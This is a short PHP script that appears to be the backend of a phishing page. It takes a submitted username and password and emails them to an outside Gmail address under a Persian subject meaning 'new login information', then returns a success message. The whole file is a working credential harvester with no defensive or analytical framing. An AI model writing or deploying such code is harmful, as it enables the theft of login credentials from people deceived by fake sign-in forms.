<?php
$to = "mazariarian1@gmail.com";
$subject = "اطلاعات ورود جدید";
$username = $_POST['username'];
$password = $_POST['password'];

$body = "نام کاربری: $username\nرمز عبور: $password";

mail($to, $subject, $body);
echo json_encode(["status" => "success"]);
?>
